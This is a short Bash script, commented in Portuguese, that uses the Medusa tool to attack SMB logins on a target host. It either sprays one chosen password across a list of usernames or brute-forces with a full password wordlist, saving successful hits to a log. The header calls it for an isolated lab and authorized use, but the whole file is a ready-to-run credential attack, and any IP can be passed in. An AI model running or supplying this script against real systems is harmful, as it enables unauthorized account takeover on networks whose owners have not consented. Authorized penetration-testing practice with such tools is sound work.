#!/usr/bin/env bash
# Password spraying em SMB com Medusa (laboratório isolado — uso autorizado)
# Uso: ./brute_smb.sh <IP_DO_ALVO> [SENHA_UNICA]
#   - Sem SENHA_UNICA: usa a wordlist completa de senhas.
#   - Com SENHA_UNICA: faz spraying dessa senha contra todos os usuarios.
set -euo pipefail

ALVO="${1:-192.168.56.101}"
SENHA="${2:-}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

if [[ -n "${SENHA}" ]]; then
  echo "[*] Password spraying: senha '${SENHA}' contra todos os usuarios"
  medusa -h "${ALVO}" -U "${DIR}/wordlists/usuarios.txt" -p "${SENHA}" \
         -M smbnt -t 4 -O "${DIR}/resultados_smb.log"
else
  echo "[*] Força bruta com wordlist completa de senhas"
  medusa -h "${ALVO}" -U "${DIR}/wordlists/usuarios.txt" \
         -P "${DIR}/wordlists/senhas.txt" \
         -M smbnt -t 4 -f -O "${DIR}/resultados_smb.log"
fi

echo "[*] Concluido. Veja resultados_smb.log (procure por [SUCCESS])."
